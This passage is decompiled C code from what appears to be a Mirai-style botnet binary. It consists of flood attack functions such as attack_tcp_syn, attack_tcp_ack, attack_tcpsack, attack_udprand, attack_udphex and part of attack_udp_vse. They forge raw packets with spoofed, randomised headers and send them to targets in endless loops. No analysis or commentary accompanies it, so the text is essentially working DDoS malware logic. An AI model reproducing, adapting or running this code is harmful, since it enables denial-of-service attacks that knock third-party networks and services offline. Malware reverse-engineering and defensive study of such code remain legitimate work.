            *(undefined4 *)((int)__buf + 0xc) = uVar5;
          }
          if (uVar7 == 0xffff) {
            sVar8 = rand_next();
            *(short *)((int)__buf + 4) = sVar8;
            *(short *)((int)__buf + 0x1c) = 999 - sVar8;
          }
          if (local_48 == 0xffff) {
            uVar9 = rand_next();
            *(undefined2 *)((int)__buf + 0x2c) = uVar9;
          }
          if (local_44 == 0xffff) {
            uVar9 = rand_next();
            *(undefined2 *)((int)__buf + 0x2e) = uVar9;
          }
          if (cVar1 == '\0') {
            uVar5 = rand_next();
          }
          else {
            uVar5 = *(undefined4 *)((int)__buf + 0x10);
          }
          *(undefined4 *)((int)__buf + 0x28) = uVar5;
          if (cVar12 != '\0') {
            rand_str((int)__buf + 0x34,uVar2);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar9 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar9;
          *(undefined2 *)((int)__buf + 0x22) = 0;
          uVar9 = checksum_generic((int)__buf + 0x18,0x14);
          *(undefined2 *)((int)__buf + 0x22) = uVar9;
          *(undefined2 *)((int)__buf + 0x32) = 0;
          uVar9 = checksum_tcpudp((int)__buf + 0x18,(int)__buf + 0x2c,
                                  *(undefined2 *)((int)__buf + 0x30),local_40);
          *(undefined2 *)((int)__buf + 0x32) = uVar9;
          __addr = (sockaddr *)(local_58[0] * 0x18 + param_2);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)__buf + 0x10);
          __addr->sa_family = 2;
          __addr->sa_data[0] = '\0';
          __addr->sa_data[1] = '\0';
          sendto(__fd,__buf,local_3c,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_socket @ 004028fc ----
void attack_socket(undefined4 param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  undefined2 uVar8;
  void *__s;
  uint *puVar2;
  uint *puVar3;
  uint uVar4;
  int *piVar5;
  int iVar6;
  ssize_t sVar7;
  uint extraout_v1;
  uint __n;
  longlong lVar9;
  uint local_2fc0 [3000];
  uint auStack_e0 [32];
  sockaddr local_60;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  socklen_t local_40;
  int local_3c;
  undefined4 *local_38;
  int *local_34;
  socklen_t *local_30;
  sockaddr *local_2c;
  
  uVar1 = attack_get_opt_int(param_3,param_4,0,0x200);
  __n = uVar1 & 0xffff;
  uVar8 = attack_get_opt_int(param_3,param_4,7,0xffff);
  __s = malloc(uVar1 & 0xffff);
  local_60.sa_family = 2;
  local_60.sa_data._2_4_ = *(undefined4 *)(param_2 + 0x10);
  local_60.sa_data._0_2_ = uVar8;
  memset(__s,0,uVar1 & 0xffff);
  puVar2 = local_2fc0;
  do {
    *puVar2 = 0xffffffff;
    puVar3 = puVar2 + 3;
    puVar2[1] = 0;
    puVar2[2] = 0;
    puVar2 = puVar3;
  } while (puVar3 != auStack_e0);
  local_38 = &local_50;
  local_34 = &local_3c;
  do {
    local_3c = 0;
    local_40 = 4;
    local_30 = &local_40;
    local_2c = &local_60;
    puVar2 = local_2fc0;
    do {
      uVar1 = puVar2[1];
      if (uVar1 == 1) {
        memset(auStack_e0,0,0x80);
        uVar4 = *puVar2;
        local_44 = 10;
        local_4c = 0;
        uVar1 = uVar4 + 0x1f;
        if (-1 < (int)uVar4) {
          uVar1 = uVar4;
        }
        auStack_e0[(int)uVar1 >> 5] = 1 << (uVar4 & 0x1f);
        local_48 = 0;
        local_50 = 0;
        iVar6 = __select64(uVar4 + 1,0,auStack_e0,0,local_38);
        if (iVar6 == 1) {
          getsockopt(uVar4,0xffff,0x1007,local_34,local_30);
          if (local_3c == 0) {
            puVar2[1] = 2;
          }
          else {
LAB_00402bcc:
            close(uVar4);
            puVar2[1] = 0;
LAB_00402ae8:
            puVar2[2] = 0;
          }
        }
        else {
          if (iVar6 == -1) {
            close(uVar4);
            puVar2[1] = 0;
            puVar2[2] = 0;
          }
          uVar1 = puVar2[2];
          lVar9 = __time64(0);
          if ((0xffffffff < lVar9) ||
             (((int)((ulonglong)lVar9 >> 0x20) == 0 && (uVar1 + 5 < (uint)lVar9))))
          goto LAB_00402bcc;
        }
      }
      else if (uVar1 == 2) {
        if (__n == 1) {
          iVar6 = rand();
          __n = iVar6 % 400 + 500U & 0xffff;
        }
        rand_str(__s,__n);
        uVar4 = *puVar2;
        sVar7 = send(uVar4,__s,__n,0x4000);
        if ((sVar7 == -1) && (piVar5 = __errno_location(), *piVar5 != 0xb)) goto LAB_00402bcc;
      }
      else if (uVar1 == 0) {
        uVar1 = socket(2,2,0);
        *puVar2 = uVar1;
        if (uVar1 != 0xffffffff) {
          uVar4 = fcntl64(uVar1,3,0);
          fcntl64(uVar1,4,uVar4 | 0x80);
          piVar5 = __errno_location();
          *piVar5 = 0;
          iVar6 = connect(uVar1,local_2c,0x10);
          if ((iVar6 != -1) || (*piVar5 != 0x96)) {
            close(uVar1);
            goto LAB_00402ae8;
          }
          puVar2[1] = 1;
          __time64(0);
          puVar2[2] = extraout_v1;
        }
      }
      puVar2 = puVar2 + 3;
    } while (puVar2 != auStack_e0);
  } while( true );
}

// ---- attack_tcp_syn @ 00402cd4 ----

void attack_tcp_syn(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  short sVar1;
  uint uVar2;
  short sVar8;
  short sVar9;
  uint uVar3;
  int iVar4;
  int __fd;
  int iVar5;
  undefined4 uVar6;
  undefined2 uVar10;
  sockaddr *__addr;
  undefined1 *puVar7;
  ushort uVar11;
  void *__buf;
  int local_68 [2];
  uint local_60;
  void *local_5c;
  uint local_58;
  undefined4 local_54;
  undefined4 local_50;
  int local_4c;
  uint local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  undefined4 local_38;
  uint local_34;
  uint local_30;
  int local_2c;
  
  local_5c = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  sVar8 = attack_get_opt_int(param_3,param_4,3,0xffff);
  local_58 = attack_get_opt_int(param_3,param_4,4,0x40);
  local_54 = attack_get_opt_int(param_3,param_4,5,1);
  local_50 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar9 = attack_get_opt_int(param_3,param_4,7,0xffff);
  local_60 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  local_4c = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar3 = attack_get_opt_int(param_3,param_4,0xb,0);
  local_48 = attack_get_opt_int(param_3,param_4,0xc,0);
  local_44 = attack_get_opt_int(param_3,param_4,0xd,0);
  local_40 = attack_get_opt_int(param_3,param_4,0xe,0);
  local_3c = attack_get_opt_int(param_3,param_4,0xf,1);
  local_38 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar4 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_004a4cb0);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_68[0] = 1;
    iVar5 = setsockopt(__fd,0,3,local_68,4);
    if (iVar5 != -1) {
      local_34 = uVar2 & 0xff;
      sVar1 = local_50._2_2_;
      local_58 = local_58 & 0xff;
      local_68[0] = 0;
      local_54 = (int)(char)local_54;
      local_50 = local_60 & 0xffff;
      local_30 = (uVar3 & 1) << 5 | 0xffffa000;
      while (local_68[0] < (int)param_1) {
        local_2c = local_68[0];
        puVar7 = (undefined1 *)calloc(0x80,1);
        *(short *)(puVar7 + 4) = sVar8;
        *(undefined1 **)((int)local_5c + local_2c * 4) = puVar7;
        *puVar7 = 0x45;
        puVar7[1] = (char)local_34;
        *(undefined2 *)(puVar7 + 2) = 0x3c;
        puVar7[8] = (char)local_58;
        if (local_54 != 0) {
          *(undefined2 *)(puVar7 + 6) = 0x4000;
        }
        *(int *)(puVar7 + 0xc) = iVar4;
        puVar7[9] = 6;
        *(short *)(puVar7 + 0x14) = sVar1;
        *(short *)(puVar7 + 0x16) = sVar9;
        *(undefined4 *)(puVar7 + 0x10) = *(undefined4 *)(local_2c * 0x18 + param_2 + 0x10);
        *(uint *)(puVar7 + 0x18) = local_50;
        *(ushort *)(puVar7 + 0x20) =
             (ushort)local_30 | (ushort)((local_48 & 1) << 4) | (ushort)((local_44 & 1) << 3) |
             (ushort)((local_40 & 1) << 2) | (ushort)((local_3c & 1) << 1) | (ushort)local_38 & 1 |
             *(ushort *)(puVar7 + 0x20) & 0xfc0;
        *(undefined2 *)(puVar7 + 0x28) = 0x204;
        uVar11 = rand_next();
        *(ushort *)(puVar7 + 0x2a) = (uVar11 & 0xf) + 0x578;
        *(undefined4 *)(puVar7 + 0x2c) = 0x402080a;
        uVar6 = rand_next();
        *(undefined4 *)(puVar7 + 0x30) = uVar6;
        *(undefined4 *)(puVar7 + 0x34) = 0;
        local_68[0] = local_68[0] + 1;
        *(undefined4 *)(puVar7 + 0x38) = 0x1030306;
      }
      local_58 = (uint)(char)uVar3;
      do {
        for (local_68[0] = 0; local_68[0] < (int)param_1; local_68[0] = local_68[0] + 1) {
          __buf = *(void **)((int)local_5c + local_68[0] * 4);
          local_54 = (int)__buf + 0x14;
          iVar5 = local_68[0] * 0x18 + param_2;
          if (*(byte *)(iVar5 + 0x14) < 0x20) {
            local_54 = *(int *)(iVar5 + 0x10);
            uVar2 = rand_next();
            *(uint *)((int)__buf + 0x10) =
                 (uVar2 >> (*(byte *)(local_68[0] * 0x18 + param_2 + 0x14) & 0x1f)) + local_54;
          }
          if (iVar4 == -1) {
            uVar6 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar6;
          }
          if (sVar8 == -1) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar10;
          }
          if (sVar1 == -1) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar10;
          }
          if (sVar9 == -1) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar10;
          }
          if (local_60 == 0xffff) {
            uVar6 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar6;
          }
          if (local_4c == 0xffff) {
            uVar6 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar6;
          }
          if (local_58 != 0) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 0x26) = uVar10;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar10 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar10;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar10 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x28,0x28);
          *(undefined2 *)((int)__buf + 0x24) = uVar10;
          __addr = (sockaddr *)(local_68[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcp_ack @ 00403320 ----

void attack_tcp_ack(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  short sVar7;
  short sVar8;
  short sVar9;
  ushort uVar10;
  int iVar1;
  int iVar2;
  int __fd;
  int iVar3;
  uint uVar4;
  undefined4 uVar5;
  undefined2 uVar11;
  sockaddr *__addr;
  undefined1 *puVar6;
  void *__buf;
  int local_70 [2];
  uint local_68;
  void *local_64;
  uint local_60;
  uint local_5c;
  undefined4 local_58;
  int local_54;
  uint local_50;
  uint local_4c;
  uint local_48;
  uint local_44;
  undefined4 local_40;
  undefined4 local_3c;
  int local_38;
  undefined1 *local_34;
  undefined1 *local_30;
  
  local_64 = calloc(param_1,4);
  local_60 = attack_get_opt_int(param_3,param_4,2,0);
  sVar7 = attack_get_opt_int(param_3,param_4,3,0xffff);
  local_5c = attack_get_opt_int(param_3,param_4,4,0x40);
  local_58 = attack_get_opt_int(param_3,param_4,5,0);
  sVar8 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar9 = attack_get_opt_int(param_3,param_4,7,0xffff);
  local_68 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  local_54 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  local_50 = attack_get_opt_int(param_3,param_4,0xb,0);
  local_4c = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar10 = attack_get_opt_int(param_3,param_4,0xd,0);
  local_48 = attack_get_opt_int(param_3,param_4,0xe,0);
  local_44 = attack_get_opt_int(param_3,param_4,0xf,0);
  local_40 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar1 = attack_get_opt_int(param_3,param_4,0,0x200);
  local_3c = attack_get_opt_int(param_3,param_4,1,1);
  iVar2 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_004a4cb0);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_70[0] = 1;
    iVar3 = setsockopt(__fd,0,3,local_70,4);
    if (iVar3 != -1) {
      local_60 = local_60 & 0xff;
      local_5c = local_5c & 0xff;
      local_58 = (uint)(char)local_58;
      local_38 = (int)(char)uVar10;
      local_50 = (local_50 & 1) << 5 | 0x5000;
      local_4c = (local_4c & 1) << 4;
      for (local_70[0] = 0; local_70[0] < (int)param_1; local_70[0] = local_70[0] + 1) {
        local_34 = (undefined1 *)local_70[0];
        puVar6 = (undefined1 *)calloc(0x5e6,1);
        *(short *)(puVar6 + 4) = sVar7;
        *(undefined1 **)((int)local_64 + (int)local_34 * 4) = puVar6;
        *puVar6 = 0x45;
        puVar6[1] = (char)local_60;
        *(short *)(puVar6 + 2) = (short)iVar1 + 0x28;
        puVar6[8] = (char)local_5c;
        local_30 = puVar6 + 0x28;
        if (local_58 != 0) {
          *(undefined2 *)(puVar6 + 6) = 0x4000;
        }
        *(int *)(puVar6 + 0xc) = iVar2;
        puVar6[9] = 6;
        *(short *)(puVar6 + 0x14) = sVar8;
        *(short *)(puVar6 + 0x16) = sVar9;
        *(undefined4 *)(puVar6 + 0x10) = *(undefined4 *)((int)local_34 * 0x18 + param_2 + 0x10);
        *(uint *)(puVar6 + 0x18) = local_68 & 0xffff;
        *(ushort *)(puVar6 + 0x20) =
             (ushort)local_50 | (ushort)local_4c | (uVar10 & 1) << 3 | (ushort)((local_48 & 1) << 2)
             | (ushort)((local_44 & 1) << 1) | (ushort)local_40 & 1 |
             *(ushort *)(puVar6 + 0x20) & 0xfc0;
        local_34 = puVar6;
        uVar11 = rand_next();
        *(undefined2 *)(local_34 + 0x22) = uVar11;
        if (local_38 != 0) {
          *(ushort *)(local_34 + 0x20) = *(ushort *)(local_34 + 0x20) & 0xfff7 | 8;
        }
        rand_str(local_30,iVar1);
      }
      local_5c = (uint)(char)local_3c;
      local_60 = iVar1 + 0x14;
      local_58 = local_60 & 0xffff;
      local_50 = iVar1 + 0x28;
      do {
        for (local_70[0] = 0; local_70[0] < (int)param_1; local_70[0] = local_70[0] + 1) {
          __buf = *(void **)((int)local_64 + local_70[0] * 4);
          local_4c = (int)__buf + 0x14;
          iVar3 = local_70[0] * 0x18 + param_2;
          if (*(byte *)(iVar3 + 0x14) < 0x20) {
            local_4c = *(int *)(iVar3 + 0x10);
            uVar4 = rand_next();
            *(uint *)((int)__buf + 0x10) =
                 (uVar4 >> (*(byte *)(local_70[0] * 0x18 + param_2 + 0x14) & 0x1f)) + local_4c;
          }
          if (iVar2 == -1) {
            uVar5 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar5;
          }
          if (sVar7 == -1) {
            uVar11 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar11;
          }
          if (sVar8 == -1) {
            uVar11 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar11;
          }
          if (sVar9 == -1) {
            uVar11 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar11;
          }
          if (local_68 == 0xffff) {
            uVar5 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar5;
          }
          if (local_54 == 0xffff) {
            uVar5 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar5;
          }
          if (local_5c != 0) {
            rand_str((int)__buf + 0x28,iVar1);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar11 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar11;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar11 = checksum_tcpudp(__buf,(int)__buf + 0x14,local_58,local_60);
          *(undefined2 *)((int)__buf + 0x24) = uVar11;
          __addr = (sockaddr *)(local_70[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,local_50,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcpstream @ 004039e4 ----

void attack_tcpstream(void)

{
  attack_tcp_ack();
  return;
}

// ---- attack_udprand @ 004039fc ----

void attack_udprand(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  void *pvVar1;
  short sVar4;
  sa_family_t sVar5;
  uint uVar2;
  undefined *__buf;
  short sVar6;
  int __fd;
  uint uVar3;
  size_t sVar7;
  size_t __n;
  int iVar8;
  sockaddr local_48;
  undefined4 local_38;
  sockaddr *local_34;
  int local_30;
  
  pvVar1 = calloc(param_1,4);
  sVar4 = attack_get_opt_int(param_3,param_4,7,0xffff);
  sVar5 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,0,0x400);
  local_38 = attack_get_opt_int(param_3,param_4,1,1);
  local_48.sa_family = 0;
  local_48.sa_data[0] = '\0';
  local_48.sa_data[1] = '\0';
  local_48.sa_data[2] = '\0';
  local_48.sa_data[3] = '\0';
  local_48.sa_data[4] = '\0';
  local_48.sa_data[5] = '\0';
  local_48.sa_data[6] = '\0';
  local_48.sa_data[7] = '\0';
  local_48.sa_data[8] = '\0';
  local_48.sa_data[9] = '\0';
  local_48.sa_data[10] = '\0';
  local_48.sa_data[0xb] = '\0';
  local_48.sa_data[0xc] = '\0';
  local_48.sa_data[0xd] = '\0';
  if (sVar5 == 0xffff) {
    sVar5 = rand_next();
  }
  local_34 = &local_48;
  iVar8 = 0;
  while( true ) {
    if ((int)param_1 <= iVar8) {
      __n = 0x32;
      if ((char)local_38 == '\0') {
        __buf = PTR_LAB_004a4c50 + 0x4df0;
      }
      else {
        __n = uVar2 & 0xffff;
        __buf = (undefined *)malloc((uVar2 & 0xffff) + 1);
        rand_str(__buf,uVar2 & 0xffff);
      }
      do {
        for (sVar7 = 0; param_1 != sVar7; sVar7 = sVar7 + 1) {
          send(*(int *)((int)pvVar1 + sVar7 * 4),__buf,__n,0x4000);
        }
      } while( true );
    }
    sVar6 = sVar4;
    if (sVar4 == -1) {
      sVar6 = rand_next();
    }
    *(short *)param_2->sa_data = sVar6;
    __fd = socket(2,1,0);
    *(int *)((int)pvVar1 + iVar8 * 4) = __fd;
    if (__fd == -1) break;
    local_48.sa_family = 2;
    local_48.sa_data._0_2_ = sVar5;
    local_48.sa_data[2] = '\0';
    local_48.sa_data[3] = '\0';
    local_48.sa_data[4] = '\0';
    local_48.sa_data[5] = '\0';
    bind(__fd,local_34,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      local_30._0_2_ = param_2[1].sa_family;
      local_30._2_1_ = param_2[1].sa_data[0];
      local_30._3_1_ = param_2[1].sa_data[1];
      uVar3 = rand_next();
      *(uint *)(param_2->sa_data + 2) = (uVar3 >> ((byte)param_2[1].sa_data[2] & 0x1f)) + local_30;
    }
    connect(__fd,param_2,0x10);
    iVar8 = iVar8 + 1;
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_udphex @ 00403c9c ----

void attack_udphex(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  void *pvVar2;
  void *pvVar3;
  short sVar4;
  sa_family_t sVar5;
  short sVar6;
  int __fd;
  uint uVar7;
  int iVar8;
  void *pvVar9;
  int iVar10;
  sockaddr local_48;
  uint local_38;
  undefined4 local_34;
  sockaddr *local_30;
  
  pvVar2 = calloc(param_1,4);
  pvVar3 = calloc(param_1,4);
  sVar4 = attack_get_opt_int(param_3,param_4,7,0xffff);
  sVar5 = attack_get_opt_int(param_3,param_4,6,0xffff);
  local_38 = attack_get_opt_int(param_3,param_4,0,0x5b2);
  local_34 = attack_get_opt_int(param_3,param_4,1,1);
  local_48.sa_family = 0;
  local_48.sa_data[0] = '\0';
  local_48.sa_data[1] = '\0';
  local_48.sa_data[2] = '\0';
  local_48.sa_data[3] = '\0';
  local_48.sa_data[4] = '\0';
  local_48.sa_data[5] = '\0';
  local_48.sa_data[6] = '\0';
  local_48.sa_data[7] = '\0';
  local_48.sa_data[8] = '\0';
  local_48.sa_data[9] = '\0';
  local_48.sa_data[10] = '\0';
  local_48.sa_data[0xb] = '\0';
  local_48.sa_data[0xc] = '\0';
  local_48.sa_data[0xd] = '\0';
  if (sVar5 == 0xffff) {
    sVar5 = rand_next();
  }
  local_30 = &local_48;
  iVar8 = 0;
  while( true ) {
    if ((int)param_1 <= iVar8) {
      cVar1 = (char)local_34;
      uVar7 = local_38 & 0xffff;
      do {
        for (iVar8 = 0; iVar8 != param_1 << 2; iVar8 = iVar8 + 4) {
          pvVar9 = *(void **)((int)pvVar2 + iVar8);
          if (cVar1 != '\0') {
            rand_str(pvVar9,uVar7);
          }
          send(*(int *)((int)pvVar3 + iVar8),pvVar9,uVar7,0x4000);
        }
      } while( true );
    }
    rand();
    pvVar9 = calloc(0xffff,1);
    *(void **)((int)pvVar2 + iVar8 * 4) = pvVar9;
    sVar6 = sVar4;
    if (sVar4 == -1) {
      sVar6 = rand_next();
    }
    *(short *)param_2->sa_data = sVar6;
    __fd = socket(2,1,0);
    *(int *)((int)pvVar3 + iVar8 * 4) = __fd;
    if (__fd == -1) break;
    local_48.sa_family = 2;
    local_48.sa_data._0_2_ = sVar5;
    local_48.sa_data[2] = '\0';
    local_48.sa_data[3] = '\0';
    local_48.sa_data[4] = '\0';
    local_48.sa_data[5] = '\0';
    bind(__fd,local_30,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      iVar10 = *(int *)(param_2 + 1);
      uVar7 = rand_next();
      *(uint *)(param_2->sa_data + 2) = (uVar7 >> ((byte)param_2[1].sa_data[2] & 0x1f)) + iVar10;
    }
    connect(__fd,param_2,0x10);
    iVar8 = iVar8 + 1;
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_tcpsack @ 00403f54 ----

void attack_tcpsack(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  short sVar1;
  uint uVar2;
  short sVar8;
  short sVar9;
  uint uVar3;
  int iVar4;
  int __fd;
  int iVar5;
  undefined4 uVar6;
  undefined2 uVar10;
  sockaddr *__addr;
  undefined1 *puVar7;
  ushort uVar11;
  void *__buf;
  int local_68 [2];
  uint local_60;
  void *local_5c;
  uint local_58;
  undefined4 local_54;
  undefined4 local_50;
  int local_4c;
  uint local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  undefined4 local_38;
  uint local_34;
  uint local_30;
  int local_2c;
  
  local_5c = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  sVar8 = attack_get_opt_int(param_3,param_4,3,0xffff);
  local_58 = attack_get_opt_int(param_3,param_4,4,0x40);
  local_54 = attack_get_opt_int(param_3,param_4,5,1);
  local_50 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar9 = attack_get_opt_int(param_3,param_4,7,0xffff);
  local_60 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  local_4c = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar3 = attack_get_opt_int(param_3,param_4,0xb,0);
  local_48 = attack_get_opt_int(param_3,param_4,0xc,0);
  local_44 = attack_get_opt_int(param_3,param_4,0xd,0);
  local_40 = attack_get_opt_int(param_3,param_4,0xe,0);
  local_3c = attack_get_opt_int(param_3,param_4,0xf,0);
  local_38 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar4 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_004a4cb0);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_68[0] = 1;
    iVar5 = setsockopt(__fd,0,3,local_68,4);
    if (iVar5 != -1) {
      local_34 = uVar2 & 0xff;
      sVar1 = local_50._2_2_;
      local_58 = local_58 & 0xff;
      local_30 = (uVar3 & 1) << 5 | 0xffffa000;
      local_54 = (int)(char)local_54;
      local_50 = local_60 & 0xffff;
      for (local_68[0] = 0; local_68[0] < (int)param_1; local_68[0] = local_68[0] + 1) {
        rand();
        local_2c = local_68[0];
        puVar7 = (undefined1 *)calloc(0xffff,1);
        *(short *)(puVar7 + 4) = sVar8;
        *(undefined1 **)((int)local_5c + local_2c * 4) = puVar7;
        *puVar7 = 0x45;
        puVar7[1] = (char)local_34;
        *(undefined2 *)(puVar7 + 2) = 0x3c;
        puVar7[8] = (char)local_58;
        if (local_54 != 0) {
          *(undefined2 *)(puVar7 + 6) = 0x4000;
        }
        *(int *)(puVar7 + 0xc) = iVar4;
        puVar7[9] = 6;
        *(short *)(puVar7 + 0x14) = sVar1;
        *(short *)(puVar7 + 0x16) = sVar9;
        *(undefined4 *)(puVar7 + 0x10) = *(undefined4 *)(local_2c * 0x18 + param_2 + 0x10);
        *(uint *)(puVar7 + 0x18) = local_50;
        *(ushort *)(puVar7 + 0x20) =
             (ushort)local_30 | (ushort)((local_48 & 1) << 4) | (ushort)((local_44 & 1) << 3) |
             (ushort)((local_40 & 1) << 2) | (ushort)((local_3c & 1) << 1) | (ushort)local_38 & 1 |
             *(ushort *)(puVar7 + 0x20) & 0xfc0;
        *(undefined2 *)(puVar7 + 0x28) = 0x204;
        uVar11 = rand_next();
        *(ushort *)(puVar7 + 0x2a) = (uVar11 & 0xf) + 0x578;
        *(undefined4 *)(puVar7 + 0x2c) = 0x402080a;
        uVar6 = rand_next();
        *(undefined4 *)(puVar7 + 0x30) = uVar6;
        *(undefined4 *)(puVar7 + 0x34) = 0;
        *(undefined4 *)(puVar7 + 0x38) = 0x1030306;
      }
      local_58 = (uint)(char)uVar3;
      do {
        for (local_68[0] = 0; local_68[0] < (int)param_1; local_68[0] = local_68[0] + 1) {
          __buf = *(void **)((int)local_5c + local_68[0] * 4);
          local_54 = (int)__buf + 0x14;
          iVar5 = local_68[0] * 0x18 + param_2;
          if (*(byte *)(iVar5 + 0x14) < 0x20) {
            local_54 = *(int *)(iVar5 + 0x10);
            uVar2 = rand_next();
            *(uint *)((int)__buf + 0x10) =
                 (uVar2 >> (*(byte *)(local_68[0] * 0x18 + param_2 + 0x14) & 0x1f)) + local_54;
          }
          if (iVar4 == -1) {
            uVar6 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar6;
          }
          if (sVar8 == -1) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar10;
          }
          if (sVar1 == -1) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar10;
          }
          if (sVar9 == -1) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar10;
          }
          if (local_60 == 0xffff) {
            uVar6 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar6;
          }
          if (local_4c == 0xffff) {
            uVar6 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar6;
          }
          if (local_58 != 0) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 0x26) = uVar10;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar10 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar10;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar10 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x28,0x28);
          *(undefined2 *)((int)__buf + 0x24) = uVar10;
          __addr = (sockaddr *)(local_68[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_vse @ 004045b4 ----

void attack_udp_vse(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined *puVar1;
  void *pvVar2;
  uint uVar3;
  short sVar6;
  undefined1 uVar10;
  short sVar7;
  short sVar8;
  int __fd;
  int iVar4;
  undefined2 uVar9;
  sockaddr *__addr;
  undefined1 *puVar5;
  undefined4 uVar11;
  void *__buf;
  int local_40;
  int local_3c;
  undefined4 local_38;
  uint local_34;
  undefined4 local_30;
  int local_2c;
  
  pvVar2 = calloc(param_1,4);
  uVar3 = attack_get_opt_int(param_3,param_4,2,0);
  sVar6 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar10 = attack_get_opt_int(param_3,param_4,4,0x40);
  local_38 = attack_get_opt_int(param_3,param_4,5,0);
  sVar7 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar8 = attack_get_opt_int(param_3,param_4,7,0x6987);
  table_unlock_val(2);
  local_30 = table_retrieve_val(2,&local_40);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_3c = 1;
    iVar4 = setsockopt(__fd,0,3,&local_3c,4);
    puVar1 = PTR_LOCAL_ADDR_004a4cb0;
    if (iVar4 != -1) {
      local_34 = uVar3 & 0xff;
      local_38 = (int)(char)local_38;
      for (local_3c = 0; local_3c < (int)param_1; local_3c = local_3c + 1) {
        local_2c = local_3c;
        puVar5 = (undefined1 *)calloc(0x80,1);
        *(short *)(puVar5 + 4) = sVar6;
        puVar5[8] = uVar10;
